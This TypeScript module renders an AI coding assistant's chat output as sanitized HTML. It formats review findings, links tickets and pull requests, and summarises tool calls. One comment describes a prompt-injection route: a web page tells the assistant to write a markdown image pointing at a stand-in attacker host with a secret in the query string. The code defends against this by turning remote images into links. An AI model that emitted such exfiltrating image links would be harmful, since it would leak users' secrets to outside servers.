import DOMPurify from 'dompurify'
import { marked } from 'marked'
import { ticketKeys } from './outputs'

marked.setOptions({ gfm: true, breaks: false })

/** Whether a picture's address is another server's (not awak, data: or blob:). */
export function remoteSrc(src: string, origin: string): boolean {
  try {
    const u = new URL(src, origin)
    return u.protocol !== 'data:' && u.protocol !== 'blob:' && u.origin !== origin
  } catch {
    return true
  }
}

// Pictures from other servers become links. A chat shows what Claude wrote,
// and a page Claude read may have told it to write ![](https://attacker/?secret):
// the browser would fetch that by itself. The CSP blocks it too; this shows
// the address instead of a broken picture.
DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  if (node.nodeName !== 'IMG') return
  const src = node.getAttribute('src') ?? ''
  if (!remoteSrc(src, location.origin)) return
  const a = document.createElement('a')
  if (/^https?:/i.test(src)) {
    a.setAttribute('href', src)
    a.setAttribute('rel', 'noopener noreferrer')
  }
  a.textContent = `🖼 ${node.getAttribute('alt') || src}`
  node.replaceWith(a)
})

/** A code review's findings printed as a JSON block ([{file, line, summary,
 * failure_scenario, severity}]) as a short numbered list (as gui/rich.rs). */
export function findings(text: string): string {
  return text.replace(/```(json)?[ \t]*\n([\s\S]*?)\n```/g, (block, _lang, body) => {
    let list: any
    try {
      list = JSON.parse(body.trim())
    } catch {
      return block
    }
    if (!Array.isArray(list) || !list.length || !list.every((f) => f && typeof f.summary === 'string')) return block
    const one = (v: any) => String(v ?? '').trim().replace(/\n/g, ' ')
    const items = list.map((f: any, n: number) => {
      const at = one(f.file) ? '`' + one(f.file) + (f.line ? `:${f.line}` : '') + '`' : ''
      const head = [one(f.severity) ? `**${one(f.severity)}**` : '', at].filter(Boolean).join(' · ')
      const when = one(f.failure_scenario) ? `\n\n   *When:* ${one(f.failure_scenario)}` : ''
      return head ? `${n + 1}. ${head}\n\n   ${one(f.summary)}${when}` : `${n + 1}. ${one(f.summary)}${when}`
    })
    return `**${list.length} finding${list.length === 1 ? '' : 's'}**\n\n${items.join('\n\n')}`
  })
}

/** Markdown as safe HTML; with a Jira `site`, bare ticket keys ("PROJ-5761
 *  and 5774") link to its pages, but not in code or inside another link. */
export function md(text: string, site?: string | null): string {
  const html = DOMPurify.sanitize(marked.parse(findings(text), { async: false }) as string)
  return site ? linkTickets(html, site) : html
}

function linkTickets(html: string, site: string): string {
  if (typeof document === 'undefined') return html
  const t = document.createElement('template')
  t.innerHTML = html
  const walk = document.createTreeWalker(t.content, NodeFilter.SHOW_TEXT)
  const nodes: Text[] = []
  for (let n = walk.nextNode(); n; n = walk.nextNode()) if (!(n.parentElement?.closest('a, code, pre'))) nodes.push(n as Text)
  for (const n of nodes) {
    const text = n.data
    const keys = ticketKeys(text)
    if (!keys.length) continue
    const frag = document.createDocumentFragment()
    let at = 0
    for (const k of keys) {
      frag.append(text.slice(at, k.start))
      const a = document.createElement('a')
      a.href = `${site}/browse/${k.key}`
      a.target = '_blank'
      a.rel = 'noopener noreferrer'
      a.textContent = text.slice(k.start, k.end)
      frag.append(a)
      at = k.end
    }
    frag.append(text.slice(at))
    n.replaceWith(frag)
  }
  return t.innerHTML
}

/** A question's text as HTML: links, [text](url), and pull requests named
 * repo#123 / owner/repo#123 linked (from `known`, the chat's links, else
 * built on github.com when the owner is given). As gui/rich.rs does. */
export function questionHtml(text: string, known: string[], site?: string | null): string {
  const esc = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;')
  const a = (href: string, label: string) => `<a href="${esc(href)}" target="_blank" rel="noopener noreferrer">${esc(label)}</a>`
  // Ticket keys in the plain parts, on the chat's Jira site.
  const plain = (t: string) => {
    if (!site) return esc(t)
    let out = ''
    let at = 0
    for (const k of ticketKeys(t)) {
      out += esc(t.slice(at, k.start)) + a(`${site}/browse/${k.key}`, t.slice(k.start, k.end))
      at = k.end
    }
    return out + esc(t.slice(at))
  }
  const re = /\[([^\]\n]+)\]\((https?:\/\/[^\s)]+)\)|(https?:\/\/[^\s<>"']+)|(?<![\w\/.-])((?:[\w.-]+\/)?[\w.-]*[A-Za-z][\w.-]*)#(\d+)/g
  let out = ''
  let at = 0
  for (const m of text.matchAll(re)) {
    out += plain(text.slice(at, m.index))
    at = m.index! + m[0].length
    if (m[1]) out += a(m[2], m[1])
    else if (m[3]) {
      const tail = (m[3].match(/[.,;:!?)\]'"]+$/) || [''])[0]
      const u = tail ? m[3].slice(0, -tail.length) : m[3]
      out += a(u, u) + esc(tail)
    } else {
      const [owner, repo] = m[4].includes('/') ? [m[4].slice(0, m[4].lastIndexOf('/')), m[4].slice(m[4].lastIndexOf('/') + 1)] : [null, m[4]]
      const tail = `/${repo}/pull/${m[5]}`
      const hit = known
        .filter((u) => !owner || u.includes(`/${owner}/${repo}/`))
        .map((u) => {
          const i = u.indexOf(tail)
          const after = i < 0 ? '' : u.slice(i + tail.length)
          return i >= 0 && (after === '' || /^[/?#]/.test(after)) ? u.slice(0, i + tail.length) : null
        })
        .find((u) => u)
      const url = hit ?? (owner ? `https://github.com/${owner}/${repo}/pull/${m[5]}` : null)
      out += url ? a(url, m[0]) : esc(m[0])
    }
  }
  return out + plain(text.slice(at))
}

/** One-line description of a tool call. */
export function toolSummary(b: any): string {
  const i = b.input ?? {}
  switch (b.name) {
    case 'Bash':
      return i.command ?? ''
    case 'Read':
    case 'Write':
    case 'Edit':
    case 'NotebookEdit':
      return i.file_path ?? i.notebook_path ?? ''
    case 'Grep':
    case 'Glob':
      return `${i.pattern ?? ''}${i.path ? '  in ' + i.path : ''}`
    case 'WebFetch':
      return i.url ?? ''
    case 'WebSearch':
      return i.query ?? ''
    case 'Task':
    case 'Agent':
      return i.description ?? ''
    case 'TodoWrite':
      return `${(i.todos ?? []).length} todos`
    default: {
      const first = Object.values(i).find((v) => typeof v === 'string') as string | undefined
      return first ?? ''
    }
  }
}

/** A piece of a message you sent, for its colors. */
export type Part = { text: string; kind: 'plain' | 'command' | 'mention' | 'link' }

/** Splits a message into plain text, commands ("/code-review" first on a
 *  line), @-mentions and links (same rules as the desktop app, rich.rs). */
export function messageParts(text: string, known: string[] = []): Part[] {
  const out: Part[] = []
  const push = (t: string, kind: Part['kind']) => {
    if (!t) return
    const last = out[out.length - 1]
    if (last && kind === 'plain' && last.kind === 'plain') last.text += t
    else out.push({ text: t, kind })
  }
  text.split('\n').forEach((line, n) => {
    if (n > 0) push('\n', 'plain')
    let rest = line
    const cmd = /^(\s*)(\/[\p{L}\p{N}_:.-]+)(?=\s|$)/u.exec(rest)
    if (cmd) {
      push(cmd[1], 'plain')
      push(cmd[2], 'command')
      rest = rest.slice(cmd[0].length)
    }
    // Words, whitespace kept: links and @-mentions start a word.
    for (const w of rest.split(/(\s+)/)) {
      if (/^https?:\/\//.test(w)) {
        const link = w.replace(/[.,;:)\]>!?"']+$/, '')
        push(link, 'link')
        push(w.slice(link.length), 'plain')
      } else if (w.length > 1 && w.startsWith('@')) push(w, 'mention')
      // A known command or skill mid-line ("… and do /code-review").
      else if (w.startsWith('/') && known.includes(w.slice(1).replace(/[.,;:)!?]+$/, ''))) {
        const name = '/' + w.slice(1).replace(/[.,;:)!?]+$/, '')
        push(name, 'command')
        push(w.slice(name.length), 'plain')
      }
      else push(w, 'plain')
    }
  })
  return out
}
